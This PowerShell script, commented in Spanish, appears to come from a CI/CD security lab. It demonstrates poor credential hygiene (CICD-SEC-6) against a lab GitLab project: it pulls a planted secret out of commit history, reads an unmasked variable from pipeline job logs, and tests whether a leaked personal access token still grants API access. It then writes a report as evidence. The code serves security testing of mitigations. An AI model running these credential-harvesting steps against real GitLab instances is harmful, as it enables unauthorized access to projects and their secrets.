<#
.SYNOPSIS
  CP-02 (CICD-SEC-6): higiene deficiente de credenciales. Como P1, demuestra tres
  defectos: (a) una credencial recuperable del HISTORIAL del repositorio;
  (b) una variable sin enmascarar que queda IMPRESA en el registro del trabajo;
  (c) un TOKEN de larga duracion con permisos amplios que, si se filtra, da acceso
  a la API. Escribe el informe en cp-02/resultados/ (el token va truncado).
  Re-ejecutable: contra el estado mitigado cada parte deberia fallar. Sin root.
.PARAMETER SinPreparar
  No restaurar el .gitlab-ci.yml inicial del consumidor (Asegurar-Pipeline-Inicial),
  preparacion del laboratorio que no forma parte del ataque. Se omite al verificar la
  mitigacion (p. ej. en la pasada acumulativa, cuando main esta protegida por CP-03 y la
  restauracion seria rechazada). Por defecto (sin el switch) se comporta como siempre.
#>
param([switch]$SinPreparar)
. (Join-Path $PSScriptRoot '../../Ataques-Comun.ps1')

$proyecto = 'tfm/equipo-a/app-objetivo'
$tHist = 'TESTIGO-CP02-HIST-4b8e1d6a'
$tLog  = 'TESTIGO-CP02-LOG-9c2f5a71'
$valores = Leer-Env
Push-Location $DirDocker
try {
    Iniciar-Ataque $valores
    Write-Host '== CP-02: autenticando como P1' -ForegroundColor Cyan
    $tk = Token-Perfil 'p1-dev' 'LAB_P1_PASSWORD' $valores
    $id = (Api-Como $tk GET "/projects/$([Uri]::EscapeDataString($proyecto))").id

    # (a) Credencial en el historial
    Write-Host '== (a) Buscando la credencial en el historial'
    $semilla = Api-Como-Lista $tk "/projects/$id/repository/commits" | Where-Object { $_.message -like 'CP-02 semilla*' } | Select-Object -First 1
    $histTxt = ''
    if ($semilla) {
        $f = Api-Como $tk GET "/projects/$id/repository/files/$([Uri]::EscapeDataString('legacy/deploy.sh'))?ref=$($semilla.id)"
        $histTxt = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($f.content))
    }
    $okHist = $histTxt -match [regex]::Escape($tHist)

    # (b) Variable sin enmascarar impresa en el registro
    if (-not $SinPreparar) { Asegurar-Pipeline-Inicial $tk $id }
    Write-Host '== (b) Lanzando el pipeline y leyendo el registro'
    $idPl = (Api-Como $tk POST "/projects/$id/pipeline" @{ ref = 'main' }).id
    $estado = Esperar-Pipeline $tk $id $idPl
    $logTxt = ''
    foreach ($j in Api-Como-Lista $tk "/projects/$id/pipelines/$idPl/jobs") { $logTxt += Log-Trabajo $tk $id $j.id }
    $okLog = $logTxt -match [regex]::Escape($tLog)

    # (c) Token de larga duracion filtrado (se lee de resultados, simulando la fuga)
    Write-Host '== (c) Reutilizando el token de larga duracion filtrado'
    $tokFile = Join-Path $PSScriptRoot '../resultados/token-cp02.txt'
    $okTok = $false; $tokTrunc = '(no disponible)'; $scopes = ''
    if (Test-Path $tokFile) {
        $leaked = Get-Content $tokFile | Where-Object { $_ -match '^glpat-' } | Select-Object -First 1
        if ($leaked) {
            $leaked = $leaked.Trim()
            $tokTrunc = $leaked.Substring(0, [Math]::Min(12, $leaked.Length)) + '...'
            try { $meta = Api-Como $leaked GET '/personal_access_tokens/self'; $scopes = ($meta.scopes -join ','); $okTok = $meta.active -and ($meta.scopes -contains 'api') } catch { }
        }
    }

    $exito = $okHist -and $okLog -and $okTok
    $ev = @(
        "# Evidencia CP-02 (CICD-SEC-6): higiene deficiente de credenciales",
        "", "- Fecha: $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss zzz'))",
        "- Actor: p1-dev (perfil P1; autenticado con su contrasena, sin root)",
        "- Proyecto: $proyecto",
        "",
        "## (a) Credencial en el historial",
        "- Commit semilla: $(if ($semilla) { $semilla.id } else { '(no encontrado)' })",
        "- Resultado: $(if ($okHist) { "EXITO, recuperado $tHist del fichero legacy/deploy.sh en el historial" } else { 'FALLO' })",
        "",
        "## (b) Variable sin enmascarar en el registro",
        "- Pipeline #$idPl ($estado)",
        "- Resultado: $(if ($okLog) { "EXITO, el registro imprime $tLog" } else { 'FALLO' })",
        "",
        "## (c) Token de larga duracion con permisos amplios",
        "- Token filtrado (truncado): $tokTrunc",
        "- Scopes: $scopes",
        "- Resultado: $(if ($okTok) { 'EXITO, el token autentica contra la API con scope api' } else { 'FALLO o token no disponible' })",
        "",
        "## Veredicto: $(if ($exito) { 'EXITO (los tres defectos verificados)' } else { 'PARCIAL/FALLO' })"
    )
    $ruta = Escribir-Evidencia 'cp-02' $ev
    Write-Host "== Evidencia: $ruta"
    Write-Host ("CP-02 -> historial={0} registro={1} token={2}" -f $okHist, $okLog, $okTok) -ForegroundColor $(if ($exito) { 'Green' } else { 'Yellow' })
    if ($exito) { exit 0 } else { exit 1 }
}
finally { if ($tk) { Revocar-Token $tk }; Pop-Location }
